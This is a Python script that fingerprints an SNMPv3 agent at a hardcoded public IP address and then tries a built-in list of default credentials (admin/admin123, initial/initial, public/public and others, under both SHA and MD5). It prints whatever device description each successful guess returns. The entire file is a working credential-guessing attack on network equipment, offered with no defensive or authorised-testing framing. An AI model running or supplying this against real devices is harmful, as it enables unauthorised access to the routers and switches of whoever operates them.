import sys,time,random
from ber import *
from snmp import send, parse_v3, oid_str, val_repr, t_oid, t_null, build_v3
from snmp_auth import build_auth_msg

host=sys.argv[1] if len(sys.argv)>1 else '142.215.53.1'
# discovery
pkt=build_v3(random.randint(1,2**28), engineid=b'', boots=0, tm=0, user=b'', flags=0x04,
             varbinds=[(t_oid('1.3.6.1.2.1.1.1.0'),t_null())])
data,addr=send(pkt,host,timeout=4)
if not data: print('NO DISCOVERY'); sys.exit(1)
d=parse_v3(data); eid=d['engineid']; boots=d['boots']; tm=d['time']
print('ENGINE eid=%s boots=%d time=%d' % (eid.hex(),boots,tm))
combos=[
 ('admin','admin123','sha'),
 ('admin','admin123','md5'),
 ('admin','admin','sha'),
 ('initial','initial','sha'),
 ('initial','initial','md5'),
 ('snmpuser','snmpuser','md5'),
 ('public','public','sha'),
 ('private','private','sha'),
 ('admin','Admin123','sha'),
]
for user,pw,algo in combos:
    pkt,rid=build_auth_msg(random.randint(1,2**28), eid, boots, tm, user.encode(), pw, algo,
                           pdu_tag=0xA0, varbinds=[(t_oid('1.3.6.1.2.1.1.1.0'),t_null())])
    data,addr=send(pkt,host,timeout=3)
    tag='%s/%s/%s' % (user,algo,pw)
    if not data:
        print('%-26s -> timeout' % tag); continue
    r=parse_v3(data)
    desc=[]
    for vb in r['vbs']:
        if vb[0]==0x30:
            items=dec_seq(vb[1])
            if len(items)>=2:
                ot,ov=items[0]; vt,vv=items[1]
                desc.append(oid_str(ov)+'='+val_repr(vt,vv))
    print('%-26s flags=%x pdu=%x %s' % (tag,r['flags'],r['pdu_tag'],' | '.join(desc)[:150]))
    time.sleep(0.5)
